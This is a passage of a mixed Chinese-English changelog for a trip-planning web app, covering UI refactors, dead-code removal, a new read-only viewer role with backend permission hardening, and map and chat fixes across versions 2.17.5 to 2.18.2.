- **`src/components/trip/EntryActionPopover.tsx`** — `shortenDateLabel` regex 從 `\d{1,2}` 收緊為 `\d{2}` 對齊 `parseLocalDate` zero-padded contract；export 該函式給 unit test；JSDoc 280px → popover 內（layout 已改 320px）；comment drift 同步。
- **`src/components/trip/TimelineRail.tsx`** — `formatDuration(parsed.duration)` 重複呼叫合併（IIFE hoist 到 const `durLabel`）。

## [2.18.2] - 2026-05-01

### Fixed

- **`src/components/trip/IdeasTabContent.tsx`** — `loadDayEntries` 加 `Number.isInteger(dayNum) || dayNum < 1` defensive guard，與 `useTrip.fetchDay`（#180 修過的同模式）對齊。daily-check 4/30 報告捕到 8 次 `GET /api/trips/.../days/undefined → 404`，唯一沒 guard 的 GET `/days/:num` 路徑就是這裡，加 guard 阻 invalid dayNum 拼進 URL 污染 api_logs。

## [2.18.1] - 2026-04-30

**禁用 native browser dialog，全站改用 styled modal / toast**。`window.confirm` / `window.alert` / `window.prompt` 無法 style、無法 a11y trap focus、阻塞主執行緒、Mac/Windows 視覺差異大，看起來「不像我們的 app」。盤點 7 處全部換成 ConfirmModal / 新建 InputModal / Toast。

### Added

- **`src/components/shared/InputModal.tsx`**：取代 `window.prompt` 的單行 input modal。Role `dialog`、auto-focus + 全選 default value、Enter 提交 / Escape 取消、空字串自動 disable confirm（`allowEmpty` opt-in）、portal to body、150ms backdrop fade + 200ms slide-up scale 動畫，跟 ConfirmModal 視覺對齊。
- **ExplorePage region picker popover**：取代 `window.prompt` 的 region selector。Pill click → 開 popover (常用地區 chips：全部地區 / 沖繩 / 東京 / 京都 / 首爾 / 台北 + active trip's region) → 點選 setRegion，「+ 自訂地區…」 → 開 InputModal。Popover 支援 click-outside / Escape close。
- **Mockup Section 22 — Dialogs system showcase** (`docs/design-sessions/terracotta-preview-v2.html`)：4 個 frame 展示 ConfirmModal (destructive)、InputModal (single-line prompt)、Toast variants (success / error / info)、Decision matrix (when to use which)。
- **DESIGN.md 新 section「Modal Dialogs」**：禁用 native dialog 規範、surface 對應表、ConfirmModal / InputModal 細節 spec、視覺規格、現役 use case 列表。

### Changed (7 處 native dialog 改 styled modal / toast)

- `src/pages/ExplorePage.tsx` — `window.confirm`(刪除批次收藏) 改 `<ConfirmModal>`；`window.prompt`(輸入地區) 改 popover + `<InputModal>` 自訂 fallback。
- `src/pages/TripsListPage.tsx` — `window.confirm`(刪除行程) 改 `<ConfirmModal>`，handleMenuDelete 拆兩階段（trigger 開 modal / handleConfirmDelete 真執行）。
- `src/pages/SessionsPage.tsx` — `confirm`(登出其他全部裝置) 改 `<ConfirmModal>`，revokeAllConfirmOpen state 控制。
- `src/components/trip/MapFabs.tsx` — 兩處 `window.alert`(不支援定位 / 無法取得位置) 改 `showToast(..., 'error', 3000)`。
- `src/lib/tripExport.ts` — `alert`(下載失敗) 改 `showToast(..., 'error', 3000)`。

### Tests

- `tests/unit/map-fabs.test.tsx`：「地理 API 不存在 → 觸發 alert」 改驗 `showToast` spy（取代 `window.alert` mock）。
- `tests/unit/sessions-page.test.tsx`：「登出其他全部裝置」 confirmed / cancelled flow 改走 `confirm-modal-confirm` / `confirm-modal-cancel` testid（取代 `vi.stubGlobal('confirm', ...)`）。

### Internal

- verify gate: tsc clean / 148 test files / 1265 tests pass。
- `mockup` 對應 src `<ConfirmModal>` / `<InputModal>` / `<Toast>` 視覺一致；DESIGN.md decision matrix 給未來 PR 參考。

## [2.18.0] - 2026-04-30

**共編設定升格獨立頁面 + 新增 viewer role + ConfirmModal + QA medium/low fix**:User /qa 後拍板「移除既有 InfoSheet 內嵌 collab,改 standalone page」+ 加 viewer(檢視成員,read-only collaborator)。同 PR 順手清掉 QA 報告的 medium(F3)+ low(L1)findings。

### Added

- **新 route `/trip/:tripId/collab`** + `src/pages/CollabPage.tsx`(獨立頁面,共用 `.tp-titlebar` chrome,左側 back 回前頁,右側無 actions,body 是 `<CollabPanel>`)。
- **`src/components/trip/CollabPanel.tsx`**(新):共編 panel body,包含 hint / member list(3-tier role)/ pending invitations / add form。從 CollabSheet 的 v2.17 設計演進。
- **`src/components/shared/ConfirmModal.tsx`**(新):取代 `window.confirm()` 的 styled destructive 對話框。支援 Escape / backdrop dismiss / busy state / focus auto-trap。
- **viewer role**(3-tier:owner / member / viewer):
  - `Migration 0043`:`trip_permissions.role` CHECK 加 'viewer'(SQLite recreate-table)
  - `Migration 0044`:`trip_invitations.role` CHECK 加 'viewer'
  - `src/types/api.ts`:加 `CollabRole` type alias(`'owner' | 'admin' | 'member' | 'viewer'`)
- **role chip dropdown**:CollabPanel 內的 member / viewer chip 點擊展開選單,可在 member ↔ viewer 切換(owner / admin chip 不可改)。
- **新增成員 role selector**:`+ 新增` form 下方 pill row 可選預設 role(預設「共編成員」,可切「檢視成員」)。
- **Backend `PATCH /api/permissions/:id`**:新 endpoint,body `{ role: 'member' | 'viewer' }`。Validation 拒 `'owner'/'admin'` 升級攻擊。No-op 直接 200(避免 audit log noise)。
- **Mockup Section 21 — Collab Page**:Desktop / Compact / ConfirmModal / Toast variants 4 個 frame。加 `i-check` SVG symbol(原 mockup 沒有)。

### Changed

- **TripsListPage `EmbeddedActionMenu` onCollab**:從 `setCollabTripId(state)` 改 `navigate('/trip/:id/collab')`,移除 InfoSheet wrapper + CollabSheet import。
- **TripsListPage `handleMenuCollab`**(card kebab menu):同上,navigate 取代 sheet。
- **TripPage `?sheet=collab` URL deeplink**:redirect 到 `/trip/:id/collab`(legacy URL 相容,replace history)。其他 sheet keys 仍走 InfoSheet path(兼容)。
- **CollabSheet**(legacy InfoSheet body)變 thin wrapper:`<CollabPanel tripId={...} />` — 確保所有 entry path 視覺一致(將來整批拔 InfoSheet wrapper 時可一併刪)。
- **POST /api/permissions** validation 接受 `viewer` role(原本 reject 任何 non-member/non-admin)。

### Security (review hardening)

- **viewer role 真正 read-only**(`functions/api/_auth.ts`):pre-merge review 抓到 `hasPermission()` 不區分 role,viewer 雖在 UI 顯示「檢視成員」但 backend 17 個 write endpoint 都會放他過。新增 `hasWritePermission()` 排除 viewer,並 migrate 所有 write path(`trips/[id]` PUT、`trip-ideas` POST/PATCH/DELETE、`trip-pois` PATCH/DELETE、`entries` PATCH/DELETE/copy/batch、`days/[num]` PUT、`docs/[type]` PUT、`pois/[id]` PATCH、`requests` POST)。Read path(`trip-ideas` GET、`requests` GET、`requests/[id]` GET / events SSE)續用 `hasPermission` 維持 viewer 可讀。新測試 `tests/unit/has-write-permission.test.ts` 7 例 pin SQL filter 防回歸。

### Fixed (QA medium/low findings)

- **F3 — TripsListPage mobile tabs 換行**(`src/pages/TripsListPage.tsx`):4 tab `flex: 1` 平分時 375px viewport 「全部 N」 文+count 撐爆 ~85px 寬度,斷成「全 / 部」兩行。改 `.tp-trips-tabs` 容器 `overflow-x: auto` + tab `white-space: nowrap; flex-shrink: 0`,對齊 mockup `.tp-add-subtab` pattern。Tab 不換行,user 滑動切換。
- **L1 — `.map-highlight` orphan CSS**(`css/tokens.css`):整段 `.map-highlight` + `@keyframes map-highlight-pulse` 移除(無 src 引用)。

### Tests

- `tests/unit/collab-sheet.test.tsx`:revoke test 改 click ConfirmModal confirm button(原 `window.confirm` mock 不再有效)。

### Dev notes

- DocEntry / docs 結構不動(export 流程仍用),CollabSheet thin shim 保留(兼容 TripSheetContent 內 case 'collab')。
- 共編 sheet 升格 page 後,user 從 `/trips` card 點「共編」 → `/trip/:id/collab` (新 page)→ click 「← 返回前頁」 → 回 `/trips`。Browser back / forward 自然運作。
- Owner role 不可被 PATCH/DELETE — 維持既有 ownership transfer 走另外 endpoint(未來實作)。

## [2.17.17] - 2026-04-30

**6 個 trip sheet feature 整批移除 + AccountPage avatar fix**:User /qa 找到 critical issue —`/trip/:id` 永遠 redirect 到 TripsListPage embedded mode,`EmbeddedActionMenu` 只暴露 5 項(共編 + 列印 + 4 download),其餘 6 個 sheet 完全沒 UI 入口。User 拍板「移除」。

### Removed (Critical F1: 6 unreachable sheets + dead code chain)

**Dead component files(0 user-reachable render path):**
- `src/components/trip/OverflowMenu.tsx`(整個 component,12 個 OVERFLOW_ITEMS)
- `src/components/trip/SuggestionSheet.tsx`(AI 建議 sheet body)
- `src/components/trip/FlightSheet.tsx`(航班 sheet body)
- `src/components/trip/TodayRouteSheet.tsx`(今日路線 sheet body)
- `src/components/trip/DocCard.tsx`(checklist / backup / emergency sheet body)
- `src/components/trip/TripSheetContent.tsx`(switch case 9 個 sheet keys 整個 dispatcher,包含 ACTION_MENU_GRID 9-button + ACTION_MENU_EXPORTS 5-row dead grids)

**Dead UI logic in TripPage(`{!noShell && <TitleBar actions={...} />}` 整段):**
- 5 個 button(加景點 / 建議 / 共編 / 下載 + OverflowMenu)
- `handlePanelItem` callback
- `handleTripChange` callback(trip-select sheet 用)
- `sheetTrips` / `sheetTripsLoading` state(trip-select sheet 用)
- `colorMode` / `setColorMode`(appearance sheet 用)
- `currentDay` / `docs` props(都 only fed to TripSheetContent)
- TripPage 改成 inline render `<CollabSheet>` for `activeSheet === 'collab'`(唯一還活著的 sheet)
- `?sheet=` URL param 從 `SHEET_TITLES` allowlist 改成 hardcode `=== 'collab'` check
- `Icon` / `TitleBar` import 一起拔(now unused)

### Fixed (High F2: AccountPage avatar 跟 sidebar 不一致)

- `AccountPage.tsx:236` 從 `user.email.charAt(0).toUpperCase()` 改用 `displayName.charAt(0).toUpperCase()`,跟 `DesktopSidebar:204` `user.name` 一致。User "Ray" + email "lean.lean@..." 現在 hero 跟 sidebar 都顯示「R」。

### Moved

- `DocEntry` type 從已刪 `src/components/trip/DocCard.tsx` 搬到 `src/types/trip.ts`(被 `useTrip.ts` + `lib/tripExport.ts` import,export 流程還活著)。

### Removed tests

- `tests/unit/overflow-menu-divider.test.tsx`(測 deleted OverflowMenu divider 邏輯)
- `tests/unit/trip-page-titlebar-actions.test.tsx`(測 deleted TripPage TitleBar 4 actions)
- `tests/unit/trip-page-titlebar.test.tsx`(測 deleted TripPage standalone TitleBar mount)
- `tests/unit/quick-panel.test.js`(asserts OverflowMenu imports + 12 OVERFLOW_ITEMS keys)

### Stats

**Net -14 files / -1500+ lines,precache 2189.65 → 2164.35 KiB(-25 KiB)。** 1316 → 1258 tests(58 個跟 deleted dead 一起刪)。

## [2.17.16] - 2026-04-30

**Dead code + @deprecated 整批清除**:User 拍板「dead code 跟 deprecated 都刪」。

### Removed

**Dead files(0 references):**
- `src/hooks/useTripSelector.ts`(只有 self-reference)
- `src/hooks/useRequests.ts`(只有 self-reference)
- `src/lib/demote-strategy.ts` + `tests/unit/demote-strategy.test.ts`(test 在測 dead src)
- `src/components/trip/DemoteConfirmModal.tsx`(只有 stale doc comment 提到)
- `src/components/shell/BottomNavBar.tsx`(自帶 `@deprecated`,沒人 render)
- `tests/unit/mobile-bottom-nav-route.test.tsx` / `mobile-bottom-nav-entries.test.tsx` / `mobile-bottom-nav-optional-clear-sheet.test.tsx`(全部測 deleted BottomNavBar)

**Deprecated props / fields:**
- `DesktopSidebar` 的 `isAdmin?: boolean` prop(自標 `@deprecated`,PR-O 後管理 nav 已廢)+ `DesktopSidebarConnected` 的 `const isAdmin = ...` 計算 + `isAdmin={isAdmin}` 傳遞。
- `Request` interface 的 `title?: string` / `body?: string` / `processedBy?: string | null` 欄位(自標 `@deprecated`,grep 確認 src + functions 都沒人讀)。

**Stale doc comments:**
- `src/components/trip/TimelineRail.tsx:596` 移除 DemoteConfirmModal pattern 引用。
- `src/pages/TripPage.tsx:682` 拿掉 BottomNavBar 退役歷史 prefix。
- `src/components/shell/GlobalBottomNav.tsx` JSDoc 簡化 — 拿掉 BottomNavBar 取代史 + 4 action 遷移細節(那些是 transition note,已過時)。
- `tests/unit/trip-page-titlebar.test.tsx:37` 拿掉 `vi.mock('BottomNavBar')`(TripPage 早就不 import 了)。
- `tests/unit/a11y-axe-core.test.tsx` 拿掉 BottomNavBar import + axe test case。

### Tests

- `requests-api.test.js > Request type definition`:`marks title and body as deprecated` → `legacy title/body/processedBy fields purged`(改成 negative assertion)。

### Stats

- Net **-12 files / -1100+ lines**。1316 → 1286 tests(30 個跟 deleted dead files 一起刪)。

## [2.17.15] - 2026-04-30

**MapPage day-tabs / GlobalBottomNav 重疊修正**:User 拍 v2.17.14 後反饋 day nav 跟 bottom nav 重疊。

### Fixed

- **MapPage `.map-page-wrap` overlap with fixed bottom-nav**(`src/pages/MapPage.tsx`)
  - v2.17.14 把 MapPage 包進 AppShell + GlobalBottomNav,但保留 `.map-page-wrap { height: 100dvh }`(原本沒包 AppShell 時對的)。
  - AppShell 在 mobile 已經 reserve `padding-bottom: var(--nav-height-mobile, 88px)` 給 fixed bottom-nav,wrap 撐到 100dvh 等於蓋過 bottom-nav 88px,day-tabs(從 wrap 底部往上排)就跟 5-tab 重疊。
  - 改 `height: 100%` 對齊 ChatPage `.tp-chat-shell` pattern — wrap 填滿 main content-area(不含 padding-bottom),day-tabs 自然落在 bottom-nav 上方。

## [2.17.14] - 2026-04-29

**Standard TitleBar 對齊 + Map 拿 back + 加 BottomNav**:User 拍板「行程/探索沒用標準 title 要調整」「地圖不需要回前頁箭頭」「缺少底部 tool bar」。三頁 layout 對齊統一規範。

### Fixed

- **TripsListPage TitleBar full-width**(`src/pages/TripsListPage.tsx`):
  - TitleBar 從 `.tp-trips-inner`(max-width 1100px)拉出,放回 `.tp-trips-shell` 直接子層,sticky 對齊 viewport edge。
  - `.tp-trips-shell` 移除 `padding: 32px 16px 64px`(原 32px top push TitleBar 離 viewport edge),改讓 `.tp-trips-inner` 自己 handle `padding: 24px 16px 64px`。
- **ExplorePage TitleBar full-width**(`src/pages/ExplorePage.tsx`):TitleBar 從 `.explore-wrap`(max-width 960px + padding 24px)拉出,放回 `.explore-shell` 直接子層,sticky 對齊 viewport edge。
- **MapPage 移除 back button + 加 AppShell 包 GlobalBottomNav**(`src/pages/MapPage.tsx`):
  - 移除 `back={onBack}` + 對應 `onBack` callback(原邏輯:有 `urlEntryId` → 回 `/trip/:id/stop/:eid`,否則 → 回 `/trip/:id`)。
  - 新增 import:`AppShell` / `DesktopSidebarConnected` / `GlobalBottomNav` / `useCurrentUser`。
  - `return` 從 `<div className="map-page-wrap">` 改成 `<AppShell sidebar={...} main={...} bottomNav={<GlobalBottomNav authed={!!user} />} />`,對齊 ChatPage / TripsListPage / ExplorePage 的 standard layout。

### Changed

- **Mockup S20 map 拿掉 back button**:4 處 frame(desktop overview / compact overview / loading / empty)的 `tp-preview-icon-button aria-label="返回"` 全部刪除。Frame label 註明「無 back button(地圖 nav 切換走 sidebar)」。
- **Mockup S20 map compact 加 GlobalBottomNav 視覺**:`.tp-bnav-frame` 5-tab(聊天 / 行程 / 地圖 active / 探索 / 帳號)放在 entry-cards 後面,反映 prod AppShell 結構。
- **Mockup S18 explore 對齊 standard TitleBar**:
  - Desktop frame:`.tp-btn is-ghost` → `.tp-titlebar-action`(icon+label,對齊 prod)。
  - Compact frame:`.tp-preview-icon-button` icon-only → `.tp-titlebar-action`(讓 mobile breakpoint 自動切 icon-only)。
  - Compact frame 加 GlobalBottomNav 5-tab(探索 active)。
- **Mockup S16 trips 整段對齊 standard `.tp-page-frame` pattern**:
  - 3 frames(desktop / compact / empty)從 `.tp-list-page` family 改成 `.tp-page-frame`(對齊 S17/S18/S20)。
  - `.tp-list-header` 三段(text/title/actions)改成 `<header class="tp-page-titlebar">` + `.tp-page-titlebar-title` + `.tp-page-titlebar-actions`。
  - 「搜尋 + 新增行程」 button 對齊 prod 把搜尋移進 toolbar(prod 行為),TitleBar 只放「+ 新增行程」 `.tp-titlebar-action`。
  - Compact frame 加 GlobalBottomNav 5-tab(行程 active)。

## [2.17.13] - 2026-04-29

**Map cluster 全拆 + mockup S20 FAB 對齊 prod**:User 拍板「地圖不要聚合」。所有 OceanMap entry 永遠單獨顯示 pin,不再 cluster 成數字 bubble。

### Removed

- **`OceanMap` cluster path 整段刪除**(`src/components/trip/OceanMap.tsx`):
  - 移除 `Supercluster` import + `supercluster` package + `@types/supercluster`(~10 KB precache 縮水)。
  - 移除 `clusterIcon()` divIcon helper。
  - 移除 `cluster?` prop + `autoCluster` 計算(原 default:`mode === 'overview' && pins.length > 10`)。
  - 移除 cluster path useEffect(SC index build / `getClusters` / cluster click → `getClusterExpansionZoom` zoom-in 整段)。
  - 移除 `focusStateRef` + `clusterRefreshRef` cluster path internal state。
  - 移除 `.ocean-map-cluster` CSS。
- **Cluster prop pass 全清**:`TripMapRail` / `MapPage` / `GlobalMapPage` 三處 `cluster={false}` / `cluster={undefined}` 全部拔掉(默認既非 cluster)。
- **Stale doc comment**:`GlobalMapPage` `* 點 cluster → supercluster.getClusterExpansionZoom 自動 zoom 展開` + z-index hint。

### Changed

- **Mockup S20 map FAB 對齊 prod `MapFabs`**(`docs/design-sessions/terracotta-preview-v2.html`):
  - `.tp-map-fab` size 48x48 → 44x44(對齊 prod CSS),border 1px solid → 0,gap 8px → 10px,加 `.is-active` accent variant。
  - 4 處 frame(desktop overview / compact overview / loading / empty)統一 right-bottom FAB stack:**圖層**(`i-layers`,aria-label「切換地圖圖層」)+ **我的位置**(`i-location-pin`,aria-label「定位到我的位置」)。
  - Compact frame 之前只有「定位」單顆,補上「圖層」對齊 prod 邏輯(prod 兩個 viewport 都顯示)。
  - aria-label 從「圖層」/「定位」 → 對齊 prod 的「切換地圖圖層」/「定位到我的位置」。
  - 加 `i-location-pin` SVG symbol(對齊 prod `Icon.tsx` line 54 path)。

### Tests

- `trip-map-rail-ocean-map-props.test.tsx`:`expect(props.cluster).toBe(false)` → `expect(props).not.toHaveProperty('cluster')`(回應 prop 已拔)。

## [2.17.12] - 2026-04-29

**TitleBar 規範統一 + ocean legacy purge**:把 trip-picker / overflow trigger / TripPage actions 全部收進 shared `.tp-titlebar-*` family,刪掉 V1 ocean legacy CSS 跟 unused components。

### Changed

- **Shared TitleBar action family**(`css/tokens.css`)
  - 既有 `.tp-titlebar-action`(icon+label desktop / icon-only mobile) 不變。
  - 新增 `.tp-titlebar-icon-btn` — icon-only menu trigger(取代 V1 `.ocean-tb-btn` legacy override)。
  - 新增 `.tp-titlebar-trip-picker` 系列(`.tp-titlebar-trip-menu` / `.tp-titlebar-trip-picker-name` / `.tp-titlebar-trip-picker-chevron` / `.tp-titlebar-trip-dropdown` / `.tp-titlebar-trip-row`) — Chat / Map 共用,規範:**桌機 SVG icon + 行程名 + chevron;手機 icon-only**(對齊 user 拍板的「桌機 icon+文字、手機 icon only」 title 規範)。
- **TripPage TitleBar refactor**(`src/pages/TripPage.tsx`)
  - 移除自有 `.tp-trip-titlebar-action` + `.tp-trip-titlebar-action-label` CSS,改 reuse shared `.tp-titlebar-action`。
  - 移除 `.tp-titlebar .ocean-tb-btn` legacy override + `::before { content: "⋯" }` unicode hack。
- **OverflowMenu trigger refactor**(`src/components/trip/OverflowMenu.tsx`)
  - className `.ocean-tb-btn` → `.tp-titlebar-icon-btn`。
  - `<span aria-hidden>☰</span>` + `<span class="ocean-tb-label">更多</span>` → `<Icon name="more-vert" />`(material symbols 三點 icon,aria-label 已有「更多功能」)。
- **ChatPage trip-picker refactor**(`src/pages/ChatPage.tsx`)
  - 移除 `.tp-chat-trip-picker` / `.tp-chat-trip-menu` / `.tp-chat-trip-dropdown` / `.tp-chat-trip-row` inline scope CSS。
  - JSX className 改 shared `.tp-titlebar-trip-*`,trip 標籤從 `<span class="pill">行程</span>` + 名字 改成 `<Icon name="swap-horiz" />` + 名字 + chevron。
- **MapPage trip-picker refactor**(`src/pages/MapPage.tsx`)
  - 同 ChatPage 改造,移除 `.tp-map-trip-picker` 系列 inline CSS,改用 shared class + swap-horiz icon。
- **Mockup S17 chat + S20 map 同步對齊**(`docs/design-sessions/terracotta-preview-v2.html`)
  - mockup `.tp-chat-trip-picker` → `.tp-titlebar-trip-picker` + 加 `i-swap-horiz` SVG symbol(Material swap-horiz)。
  - Map mockup 4 處 titlebar 統一加 back button(對齊 prod TitleBar `back` prop)、移除 V1「沖繩 + 大阪 + 京都」 ghost button + 「定位」 titlebar action(prod 沒有,定位走 FAB)。
  - mockup compact frame `.tp-titlebar-trip-picker` 縮回 icon-only(width 44 / no border / hide name + chevron)。

### Removed

- **V1 ocean legacy CSS**(`css/tokens.css`)— 確認無 TSX 引用後整批刪:
  - `.ocean-topbar` + `.ocean-topbar-left` / `.ocean-topbar-right` / `.ocean-brand-label` / `.ocean-tb-divider`(V1 sticky topbar shell,V2 已被 TitleBar 取代)。
  - `.ocean-nav-tabs` + `.ocean-nav-tabs button`(V1 inline nav tabs)。
  - `.ocean-tb-btn` + `.ocean-tb-ai`(V1 topbar button + AI pill variant)。
  - `.ocean-stop` 系列(`.ocean-stops` / `.ocean-stop-clickable` / `.ocean-stop-chevron` / `.ocean-stop-time` / `.ocean-stop-t` / `.ocean-stop-dur` / `.ocean-stop-icon` / `.ocean-stop-content` / `.ocean-stop-meta` / `.ocean-stop-type` / `.ocean-stop-name` / `.ocean-stop-rating` / `.ocean-stop-note` / `.ocean-stop-actions`)— V1 4-col stop card,Timeline.tsx 早已只 render TimelineRail。
  - `.ocean-round-btn` + `.ocean-travel`(V1 stop card 配件)。
  - `.ocean-overflow-wrap`(V1 topbar overflow wrapper)。
  - `body.dark .ocean-tb-btn.ocean-tb-ai` + `body.dark .ocean-stop[data-past]` dark variants。
  - `body.print-mode .ocean-topbar` print 規則。
  - 1100px breakpoint 內的 `.ocean-topbar` / `.ocean-brand-label` overrides(無對應的 base CSS)。
- **Unused components**(零 app code reference 確認後刪):
  - `src/components/shared/BreadcrumbCrumbs.tsx` + `tests/unit/breadcrumb-crumbs.test.tsx`。
  - `src/components/shared/PageNav.tsx`。
  - `src/components/shared/RequestStepper.tsx` + `tests/unit/request-stepper.test.tsx` + `tests/unit/request-stepper.test.js`。
  - `src/components/trip/DroppableIdeasSection.tsx` + `tests/unit/droppable-ideas-section.test.tsx`。
  - `src/components/trip/TodaySummary.tsx`。
- **Stale test assertions**(`tests/unit/pr2-tokens.test.ts`)— 移除 V1 dead class regression checks(`.ocean-tb-ai` Ocean fill / `.ocean-topbar` blur token / AI pill 互動 states)。

### Fixed

- **TripsListPage `.tp-trips-grid` mobile overflow**(`src/pages/TripsListPage.tsx`)— `repeat(2, 1fr)` 等同 `repeat(2, minmax(auto, 1fr))`,當 card title 寬於 1fr 計算值時 column auto 撐大,第二 col 超出 grid right edge(實測 viewport 390px,第二 card right = 418px,overflow 28px)。改 `repeat(2, minmax(0, 1fr))` 強制 min: 0。

## [2.17.11] - 2026-04-29

**Account page mockup parity + DesktopSidebar 去重**:User 拍板七項 finding,prod source 動兩處,mockup 反向更新對齊 prod 多項。

### Changed

- **DesktopSidebar 移除「帳號」 nav item** — User「桌機版 sidebar 不用帳號 避免重複」。Desktop 只剩 4 個 nav(聊天 / 行程 / 地圖 / 探索),user 透過底部 `.tp-account-card` user chip 進 `/account`。Mobile `GlobalBottomNav` 維持 5 tab 含「帳號」(底部空間有限,沒底部 user chip)。
- **AccountPage 登出 row 加強 destructive visual + icon 改 `x-mark`** — User AC6 拍板 mockup destructive style。原本 `arrow-left` icon 在 light-tan background red icon 視覺不夠 destructive;改 `x-mark` icon + CSS `.tp-account-row.is-danger` 加 title + helper 也繼承 red(原本只 row container set color,被 title/helper explicit color override 掉)。
- **Mockup `terracotta-preview-v2.html` Section 19 Account profile 對齊 prod**:
  - AC1 layout 從 horizontal(avatar 左 + 內容右)改 vertical centered(avatar 居中 + 名/email/stats 直排)
  - AC3 stats 從 inline 一行 `<strong>5</strong>個行程` 改 3-column grid stack(每個 stat 大數字 + 下面 label)
  - AC4 移除「共編設定」 row(共編 context 在 trip-level,不在 account global)
  - AC7 登出 helper 文案「會清除本地未同步資料」 → 「清除目前裝置的登入狀態」對齊 prod 中性描述

### Fixed

- **DesktopSidebar test 同步**:`logged-in 顯示 5 nav` → `logged-in 顯示 4 nav` test 對齊新 IA(帳號移到底部 user chip)

## [2.17.10] - 2026-04-29

**Multi-user chat 其他 collaborator 訊息照 LINE 群組規則顯示**:User 拍板共編 trip 的「其他人訊息」用 LINE 群組 layout(左側 + avatar + sender 名 bubble 上方),自己 + AI 維持原 layout。

### Added

- **新 row class `.tp-chat-msg-row.is-other-user`** — 其他 collaborator 訊息靠左,同 AI 一致 column flow
- **新 bubble class `.tp-chat-msg-other-user`** — secondary bg + border + bottom-left-radius 4px(類 AI bubble 但獨立 class 留未來區分空間)
- **新 sender name `.tp-chat-msg-sender-name`** — bubble 上方顯示 sender 名,11px caps + letter-spacing + muted color(LINE 群組對方訊息 sender 標示)
- **新 avatar `.tp-chat-avatar.is-other-user`** — secondary bg + border + sender 首字 initial(取代 AI 的深棕 background)
- **新 meta align `.tp-chat-msg-time-other-user`** — 時間 align flex-start + margin-left 對齊 avatar 後

### Changed

- ChatMessage render 邏輯重排:`isOtherUser = !isAssistant && m.submittedBy && m.submittedBy !== user.email`
- bubble wrap 加 `.tp-chat-msg-bubble-wrap`(flex column)讓 sender name + bubble 垂直排
- 三種 layout:**自己**(右側 accent)/ **其他人**(左側 LINE-style)/ **AI**(左側 + AI avatar)

## [2.17.9] - 2026-04-29

**Multi-user chat sender bug fix**:User 反饋 7 天行程(HuiYun owner + Ray 共編)的 chat 歷史訊息 sender 名稱錯——v2.17.2 我把 user message meta 改用 `useCurrentUser().displayName`(永遠是當前登入者),但歷史訊息可能是其他 collaborator 送的,應該標原 sender 名稱。

### Fixed

- **Chat user message bubble meta sender 改用訊息原 sender** — `ChatMessage.submittedBy` 欄位從 `tp_request.submittedBy` email 帶過來;render 時用 `m.submittedBy.split('@')[0]` 當 displayName,fallback 才是當前登入者 displayName。Optimistic 新訊息用當前 `user.email` 為 sender。

## [2.17.8] - 2026-04-29

**Map FAB stretch bug 修 + Mobile gestures 顯式啟用**:User 截圖反饋 trip-bound MapPage 的 layers/target FAB 跑到左中而非右下,加上手機需要明確的手勢操作。

### Fixed

- **`.tp-map-fabs` box stretch 全屏 bug** — computed style 量到 `top: -16px; left: -16px; width: 100%`,FAB 跑到地圖左上而非 mockup 規範的右下。`absolute` 在沒設 `top`/`left` 時某些 layout context 會自動 pull box 到 `0, 0`,加上 `right: 16; bottom: 16` 變 stretch 全屏。Force 加 `top: auto; left: auto; width: max-content; height: max-content;` 強制 box shrink-fit content。

### Added

- **Leaflet map 顯式啟用 mobile 手勢操作** — User 反饋「手機地圖增加手勢操作」。Leaflet 1.7+ default 已 enable 所有 touch interaction(pan / pinch / double-tap),但顯式宣告 `dragging: true`、`touchZoom: true`、`doubleClickZoom: true`、`scrollWheelZoom: true`、`bounceAtZoomLimits: true` 對齊 user 預期 + 抗上游 default 變動。

## [2.17.7] - 2026-04-29

**Map + Explore + Trips list 多頁 mockup parity**:User 反饋 GlobalMapPage Day color 漸層感太重、「全覽 / 我的位置」應為 SVG icon FAB、Explore default 應 load POI grid、Title action 統一「桌機 icon+文字 / 手機 icon-only」 規範。

### Changed

- **GlobalMapPage `.tp-global-map-pill` 改 `.tp-global-map-fab`** — 「全覽 / 我的位置」從 text pill(icon+「全覽」/「我的位置」文字 + glass blur)改 SVG icon-only 圓形 FAB(44x44 + box-shadow,對齊 mockup S20 `.tp-map-fab` + `production MapFabs`)。
- **GlobalMapPage 移除 dayColor 漸層**:Mobile entry card 拿掉 `borderLeftColor: dColor` inline style(改 default border 灰色,is-active 用 accent);Sheet day-num badge 拿掉 `background: dayColor(dayNum)` 改統一 muted 灰色背景。Markers 仍保留 dayColor(polyline + marker 一致 visual)。
- **ExplorePage default load 熱門 POI grid**:User 拍板 E5 — 移除「試試熱門 POI」 onboarding empty state,mount 後 region resolved 自動 `runSearch` 帶熱門 POI grid。Region 預設「全部地區」 fallback 用熱門目的地「東京」;有 active trip → 沖繩/首爾/台北。Empty state UI 改為 fallback only(search 失敗 + 沒結果情境)。
- **Title action 統一規範 `.tp-titlebar-action`**:User 拍板「桌機 icon+文字、手機 icon-only」是所有 title 規範。新 class:`.tp-titlebar-action` pill 帶 `<span class="tp-titlebar-action-label">label</span>`,`@media (max-width: 760px)` hide label + 縮回 icon-only 圓形。Apply:
  - **ExplorePage**「♡ 我的收藏」按鈕(對齊 mockup S18 line 7192 desktop `[icon] 文字` + line 7268 compact icon-only)
  - **TripsListPage**「+ 新增行程」按鈕(對齊 mockup S16 line 6869 desktop + line 7012 compact icon-only)

### Fixed

- **ExplorePage test 同步**:`shows error toast when search query < 2 chars` test 改驗 user input 後 fetch call count 沒增加(取代「fetch 沒被 call」),因 mount auto search 會先 call 一次 fetch。

## [2.17.6] - 2026-04-29

**Map page mockup parity 細修**:對齊 mockup S20「Map Page」剩餘差異 — day tab 高度過大(user 反饋「Day 的格式不能太高」)+ mockup 沒 zoom +/- 控制(production 用 Leaflet 預設左上 zoom buttons,mockup 反向更新 spec)。

### Changed

- **`.tp-map-day-tab` 高度減扁** — `padding: 10px 14px` → `6px 14px`,`min-height: 44px` → `36px`,跟 mockup S20 underline tabs 視覺一致(扁平 strip,不搶垂直空間)。Touch target 36px 略低於 Apple HIG 44px 規範,但 day tabs 排成水平 strip 有 horizontal touch slop,可接受
- **mockup `terracotta-preview-v2.html` Section 20 加 zoom +/- 控制示意** — `.tp-map-zoom-controls` + `.tp-map-zoom-btn` pair,左上 vertical stack 對齊 production Leaflet `leaflet-control-zoom` default

## [2.17.5] - 2026-04-29

**`/map` redirect 到 trip-bound MapPage + 補 trip-picker pill**:sidebar「地圖」link 走 `/map`(GlobalMapPage),但 mockup「Map Page」spec(Reference: `src/pages/MapPage.tsx`)規範的是 trip-bound view(full-bleed map + 底部 day tabs + 底部 entry cards)。GlobalMapPage 是 cross-trip global overview(3-col layout),沒有 mockup 對應。本次:
